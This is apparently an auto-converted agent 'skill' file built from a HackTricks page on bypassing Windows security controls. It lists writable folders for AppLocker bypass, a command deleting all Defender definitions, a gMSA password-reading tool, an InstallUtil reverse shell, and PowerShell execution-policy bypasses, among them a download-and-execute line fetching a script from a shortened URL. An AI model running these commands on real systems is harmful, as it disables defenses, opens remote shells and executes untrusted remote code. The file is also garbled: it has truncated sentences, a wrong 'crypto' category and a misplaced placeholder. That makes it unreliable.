---
id: challenge-windows-security-controls-bb6c22
name: Windows Security Controls
description: An application whitelist is a list of approved software applications or executables that are allowed to be present and run on a system. The goal is to protect the environment from harmful malware and unapproved software that does not align with the specific business needs of an organization. AppLocker is Microsoft's application whitelisting solution and gives system administrators control over which applications and files users can run. It provides granular control over executables, scripts, Windows installer files, DLLs, packaged apps, and packed app installers.\ It is common for organization
category: crypto
triggers: [windows security controls, rsa, unknown, windows, security, controls]
tools: [file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-4d169c4ec89b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Windows Security Controls

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-4d169c4ec89b.json` (`TECH-A7AF1FE005A6AB1B`)
**Source validation:** `imported`

## When to use

- Windows Security Controls
- rsa
- Unknown

## Steps

### 1. Bypass

Useful Writable folders to bypass AppLocker Policy: If AppLocker is allowing to execute anything inside C:\Windows\System32 or C:\Windows there are writable folders you can use to bypass this. Commonly trusted "LOLBAS's" binaries can be also useful to bypass AppLocker. Poorly written rules could also be bypassed For example, , you can create a folder called allowed anywhere and it will be allowed. Organizations also often focus on blocking the %System32%\WindowsPowerShell\v1.0\powershell.exe exe Documented artifact: C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys C:\Windows\System32\spool\drivers\color C:\Windows\Tasks C:\windows\tracing

### 2. Check

To check the status of Defender you can execute the PS cmdlet Get-MpComputerStatus (check the value of RealTimeProtectionEnabled to know if it's active): PS C:\> Get-MpComputerStatus [...] AntispywareEnabled : True AntispywareSignatureAge : 1 AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM AntispywareSignatureVersion : {target_ip} AntivirusEnabled : True [...] NISEnabled : False NISEngineVersion : 0.0.0.0 [...] RealTimeProtectionEnabled : True RealTimeScanDirection : 0 PSComputerName : T

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

### 3. Group Managed Service Accounts (gMSA)

Microsoft developed Group Managed Service Accounts (gMSA) to simplify the management of service accounts in IT infrastructures. Unlike traditional service accounts that often have the "Password never expire" setting enabled, gMSAs offer a more secure and manageable solution: Automatic Password Management: gMSAs use a complex, 240-character password that automatically changes according to domain or computer policy. This process is handled by Microsoft's Key Distribution Service (KDC), eliminating

```bash
/GMSAPasswordReader --AccountName jkohler
```

### 4. Reverse shell:

You can use ReflectivePick or SharpPick to execute Powershell code in any process and bypass the constrained mode. For more info check: https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode.

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost={target_ip} /rport=443 /U c:\temp\psby.exe
```

### 5. PS Execution Policy

By default it is set to restricted. Main ways to bypass this policy: More can be found here

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

## Placeholders to review

`WMIC`, `NET`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
